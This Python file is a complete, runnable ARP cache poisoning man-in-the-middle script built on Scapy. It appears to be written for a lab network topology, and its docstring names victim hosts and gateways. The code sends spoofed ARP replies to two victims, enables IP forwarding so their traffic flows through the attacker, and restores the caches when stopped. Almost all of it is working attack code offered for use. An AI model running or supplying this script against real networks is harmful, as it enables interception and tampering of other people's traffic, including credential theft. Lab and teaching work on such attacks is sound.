#!/usr/bin/env python3
"""
Attack 2: ARP Cache Poisoning (Man-in-the-Middle)
===================================================
Poisons the ARP caches of two victims so all traffic between them flows
through the attacker. IP forwarding is enabled so the connection stays alive.

Topology context (natural MitM targets on s2):
  Attacker  : ws2 (10.1.0.2) or ws3 (10.1.0.3) — same broadcast domain via s1
              *** OR *** internet (10.2.0.2) on s2 side via r2

  Best demo: run from ws2, poison ws3 ↔ r1 (gateway)
    --victim1 10.1.0.3   (ws3)
    --victim2 10.1.0.1   (r1 LAN gateway)

  Alternative (inside s2): run from http, poison dns ↔ r2
    --victim1 10.12.0.20 (dns)
    --victim2 10.12.0.2  (r2 gateway on DMZ side)

Usage:
  sudo python3 attack2_arp_poison.py --victim1 10.1.0.3 --victim2 10.1.0.1 --iface ws2-eth0
"""

import argparse, time, subprocess
from scapy.all import ARP, Ether, sendp, get_if_hwaddr, getmacbyip

def get_mac(ip):
    mac = getmacbyip(ip)
    if not mac:
        raise RuntimeError(f"Cannot resolve MAC for {ip} — is host up?")
    return mac

def poison(victim_ip, victim_mac, spoof_ip, iface):
    pkt = Ether(dst=victim_mac) / ARP(
        op=2, pdst=victim_ip, hwdst=victim_mac,
        psrc=spoof_ip, hwsrc=get_if_hwaddr(iface))
    sendp(pkt, iface=iface, verbose=False)

def restore(victim_ip, victim_mac, real_ip, real_mac, iface):
    pkt = Ether(dst=victim_mac) / ARP(
        op=2, pdst=victim_ip, hwdst=victim_mac,
        psrc=real_ip, hwsrc=real_mac)
    sendp(pkt, iface=iface, count=5, verbose=False)

def main():
    ap = argparse.ArgumentParser(description="ARP Cache Poisoning MitM (Scapy)")
    ap.add_argument("--victim1", default="10.1.0.3", help="First victim IP  (default: ws3)")
    ap.add_argument("--victim2", default="10.1.0.1", help="Second victim IP (default: r1 gateway)")
    ap.add_argument("--iface",   default="eth0",     help="Attacker interface (default: eth0)")
    ap.add_argument("--interval",type=float, default=1.0, help="Seconds between poison bursts")
    args = ap.parse_args()

    print(f"[*] Resolving MACs…")
    mac1 = get_mac(args.victim1)
    mac2 = get_mac(args.victim2)
    print(f"    {args.victim1} → {mac1}")
    print(f"    {args.victim2} → {mac2}")

    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], check=True, capture_output=True)
    print("[*] IP forwarding enabled. Poisoning (Ctrl+C to stop)…")

    try:
        while True:
            poison(args.victim1, mac1, args.victim2, args.iface)
            poison(args.victim2, mac2, args.victim1, args.iface)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] Restoring ARP tables…")
        restore(args.victim1, mac1, args.victim2, mac2, args.iface)
        restore(args.victim2, mac2, args.victim1, mac1, args.iface)
        print("[+] Done.")

if __name__ == "__main__":
    main()
